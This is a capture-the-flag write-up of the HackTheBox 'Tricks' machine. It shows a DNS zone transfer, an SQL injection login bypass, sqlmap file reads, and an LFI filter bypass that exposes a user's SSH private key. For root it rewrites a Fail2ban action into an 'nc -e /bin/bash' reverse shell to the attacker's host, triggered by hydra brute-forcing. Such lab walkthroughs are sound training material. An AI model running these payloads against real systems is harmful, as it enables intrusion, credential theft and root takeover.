---
description: >-
  Tricks HackTheBox Easy Linux machine writeup covering DNS zone transfer, SQL
  injection, Nginx configuration disclosure, local file inclusion, SSH key
  access, and Fail2ban privilege escalation.
icon: linux
---

# Tricks HackTheBox Writeup: DNS Zone Transfer, SQLi and Fail2ban Abuse

{% embed url="https://app.hackthebox.com/machines/tricks" %}

{% hint style="warning" %}
**Skills:**&#x20;

* DNS zone transfers
* SQL injection
* Llocal file inclusion (LFI)
* SSH key authentication
* Fail2ban privilege escalation.
{% endhint %}

## Reconnaissance

Create a workspace and confirm that the target responds.

```bash
mkdir {nmap,content,script,exploit}

ping -c 1 10.129.17.15
```

<figure><img src="../../.gitbook/assets/image (16).png" alt="ICMP connectivity check against the target"><figcaption><p>The target responds to ICMP.</p></figcaption></figure>

Run a full TCP scan to identify open ports.

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.129.17.15 -oG allPorts
```

The scan exposes ports `22`, `25`, `53`, and `80`.

<figure><img src="../../.gitbook/assets/image (1) (1) (1).png" alt="Nmap scan showing the open ports"><figcaption><p>Open services on the target.</p></figcaption></figure>

Enumerate the detected services and versions.

```bash
nmap -sCV -p22,25,53,80 10.129.17.15 -oN targeted
```

### DNS enumeration

Use a reverse DNS lookup against the target DNS service.

```bash
dig @10.129.17.15 -x 10.129.17.15
```

The response identifies the primary domain as `trick.htb`. Add it to `/etc/hosts`.

```bash
echo '10.129.17.15 trick.htb' >> /etc/hosts
```

Test whether the DNS server permits an AXFR zone transfer.

```bash
dig @10.129.17.15 trick.htb AXFR
```

The zone transfer discloses `preprod-payroll.trick.htb`.

<figure><img src="../../.gitbook/assets/image (2) (1) (1).png" alt="DNS zone transfer disclosing the payroll subdomain"><figcaption><p>The zone transfer reveals a pre-production payroll host.</p></figcaption></figure>

Add the discovered virtual host locally.

```bash
echo '10.129.17.15 preprod-payroll.trick.htb' >> /etc/hosts
```

### SQL injection and Nginx file disclosure

The payroll application accepts the following SQL injection payload in the URL.

```
' or 1=1-- -
```

<figure><img src="../../.gitbook/assets/image (3) (1) (1).png" alt="Payroll application with the SQL injection payload"><figcaption><p>The input is reflected in a database query context.</p></figcaption></figure>

The response confirms that the parameter is vulnerable to SQL injection.

<figure><img src="../../.gitbook/assets/image (4) (1) (1).png" alt="Successful SQL injection response"><figcaption><p>The application accepts the authentication-bypass payload.</p></figcaption></figure>

Capture the request and use the following POST data.

```bash
username=' or 1=1-- -&password=
```

<figure><img src="../../.gitbook/assets/image (5) (1).png" alt="Captured vulnerable login request"><figcaption><p>The vulnerable value is sent through the `username` parameter.</p></figcaption></figure>

Use SQLMap to verify the database privileges assigned to the application user.

```bash
sqlmap -r requests.txt -p username --privileges --batch
```

The database user can read files from the host filesystem.

<figure><img src="../../.gitbook/assets/image (6) (1).png" alt="SQLMap output showing file-read privileges"><figcaption><p>The database account has file-read privileges.</p></figcaption></figure>

Read the Nginx configuration to discover additional virtual hosts.

```bash
sqlmap -r requests.txt -p username --file-read="/etc/nginx/nginx.conf" --batch
```

The configuration reveals the marketing subdomain.

```nginx
<SNIP>
server {
listen 80;
listen [::]:80;
server_name preprod-marketing.trick.htb;
<SNIP>
```

Add it to `/etc/hosts`.

```bash
echo '10.129.17.15 preprod-marketing.trick.htb' >> /etc/hosts
```

### Local file inclusion and SSH access

The marketing application exposes a `page` parameter.

<figure><img src="../../.gitbook/assets/image (7) (1).png" alt="Marketing application page parameter"><figcaption><p>The application loads content through the `page` parameter.</p></figcaption></figure>

It is vulnerable to local file inclusion through a traversal-filter bypass.

```
index.php?page=....////....////....////etc/passwd
```

The `/etc/passwd` output identifies the `michael` user.

<figure><img src="../../.gitbook/assets/image (8) (1).png" alt="LFI output showing the michael user"><figcaption><p>The local file disclosure reveals the user account.</p></figcaption></figure>

Read Michael's SSH private key through the same LFI flaw.

```
index.php?page=....////....////..../////home/michael/.ssh/id_rsa
```

<figure><img src="../../.gitbook/assets/image (9) (1).png" alt="SSH private key disclosed through local file inclusion"><figcaption><p>The LFI vulnerability exposes Michael's private SSH key.</p></figcaption></figure>

Save the key as `id_rsa`, restrict its permissions, and authenticate over SSH.

```bash
nano id_rsa

chmod 600 id_rsa
ssh michael@10.129.17.15 -i id_rsa
```

<figure><img src="../../.gitbook/assets/image (10) (1).png" alt="SSH session as michael and user flag"><figcaption><p>SSH access as Michael provides the user flag.</p></figcaption></figure>

### Privilege escalation

Check the commands Michael can run with `sudo`.

```bash
sudo -l

(root) NOPASSWD: /etc/init.d/fail2ban restart
```

Michael can restart Fail2ban as root without a password. Identify writable Fail2ban files.

```bash
find /etc/fail2ban -writable -ls 2>/dev/null
```

<figure><img src="../../.gitbook/assets/image (11) (1).png" alt="Writable Fail2ban action directory"><figcaption><p>The `action.d` directory is writable.</p></figcaption></figure>

The writable `/etc/fail2ban/action.d` directory allows modification of `iptables-multiport.conf`. Back up the configuration, then replace the ban action with a reverse shell callback.

```bash
echo "waiting"
while [[ ! -f /etc/fail2ban/action.d/iptables-multiport.conf ]]
do
        sleep 0.1
done
mv /etc/fail2ban/action.d/iptables-multiport.conf /etc/fail2ban/action.d/iptables-multiport.conf.bak
cp /etc/fail2ban/action.d/iptables-multiport.conf.bak /etc/fail2ban/action.d/iptables-multiport.conf
sed -i -e "s/actionban = .*/actionban = nc \-e \/bin\/bash 10.10.15.2 4444/g" /etc/fail2ban/action.d/iptables-multiport.conf
chmod 666 /etc/fail2ban/action.d/iptables-multiport.conf
```

Restart Fail2ban through the permitted `sudo` command.

```bash
sudo /etc/init.d/fail2ban restart
```

Start a listener on the attacker machine.

```bash
nc -nvlp 4444
```

Trigger a Fail2ban ban by making repeated SSH authentication attempts.

```bash
hydra -l michael -P `fzf-wordlists` ssh://10.129.227.180 -t 4 -f
```

The ban action executes as root and connects back to the listener, providing the root shell and flag.

<figure><img src="../../.gitbook/assets/image (3351).png" alt="Root shell and root flag"><figcaption><p>The Fail2ban action returns a root shell.</p></figcaption></figure>
